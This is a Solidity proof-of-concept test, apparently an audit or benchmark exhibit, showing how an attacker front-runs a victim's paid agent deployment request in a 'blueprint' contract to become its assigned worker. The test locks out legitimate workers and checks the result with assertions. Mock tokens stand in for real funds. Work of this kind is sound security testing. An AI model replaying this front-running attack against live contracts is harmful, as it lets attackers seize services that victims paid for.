// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L01_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    address internal worker1;
    address internal worker2;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA11CE);
        worker1 = vm.addr(0x1111);
        worker2 = vm.addr(0x2222);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();

        // Request 1: a legitimate worker claims the request successfully (probe before).
        bytes32 req1 = _createAgent(victim, bytes32(uint256(1)));
        vm.startPrank(worker1);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (bytes32(uint256(1)), req1))
        );
        vm.stopPrank();

        // Request 2: victim pays the fee, attacker front-runs and steals the worker slot.
        bytes32 req2 = _createAgent(victim, bytes32(uint256(2)));
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(bytes32(uint256(2)), req2);

        // A fresh legitimate worker can no longer claim the victim's request (probe after).
        vm.startPrank(worker2);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (bytes32(uint256(2)), req2))
        );
        vm.stopPrank();

        assertTrue(okBefore, "legit worker could not claim before attack");
        assertFalse(okAfter, "legit worker claimed after attacker");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, attacker, "attacker did not become assigned worker");
        assertEq(mockToken.balanceOf(victim), 800e18, "victim fee was not paid");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address user, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }
}
